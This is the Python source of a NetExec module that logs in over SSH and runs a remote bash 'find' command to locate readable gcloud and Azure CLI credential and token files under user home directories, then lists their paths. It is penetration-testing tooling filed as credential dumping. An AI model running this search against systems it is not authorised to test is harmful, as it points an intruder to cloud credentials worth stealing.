from nxc.helpers.misc import CATEGORY


class NXCModule:
    """
    Search for cloud CLI credential stores on Linux (complements aws-credentials).

    Module by meisterlos
    """

    name = "cloud-cli-credentials"
    description = (
        "Find GCP gcloud and Azure CLI credential/config files on Linux via SSH."
    )
    supported_protocols = ["ssh"]
    category = CATEGORY.CREDENTIAL_DUMPING

    def __init__(self):
        self.search_path = "/home /root"

    def options(self, context, module_options):
        r"""SEARCH_PATH    Space-separated find roots (default: "/home /root")"""
        if "SEARCH_PATH" in module_options:
            self.search_path = module_options["SEARCH_PATH"]

    def on_login(self, context, connection):
        if getattr(connection, "server_os_platform", "") != "Linux":
            context.log.display("Target is not Linux; skipping cloud-cli-credentials")
            return

        gcp_names = (
            "-path '*/.config/gcloud/credentials.db' -o "
            "-path '*/.config/gcloud/application_default_credentials.json' -o "
            "-path '*/.config/gcloud/access_tokens.db' -o "
            "-name 'credentials.db' -path '*/.config/gcloud/*'"
        )
        azure_names = (
            "-path '*/.azure/accessTokens.json' -o "
            "-path '*/.azure/azureProfile.json' -o "
            "-path '*/.azure/msal_token_cache.json' -o "
            "-path '*/.azure/msal_http_cache.bin'"
        )
        payload = (
            f"(find {self.search_path} -type f \\( {gcp_names} \\) -readable 2>/dev/null; "
            f"find {self.search_path} -type f \\( {azure_names} \\) -readable 2>/dev/null) | sort -u"
        )
        output = connection.execute(f'/bin/bash -c "{payload}"')
        if not output:
            context.log.fail("No GCP/Azure CLI credential files found")
            return

        context.log.success("Cloud CLI credential files:")
        for line in output.splitlines():
            if line.strip():
                context.log.highlight(line.rstrip())
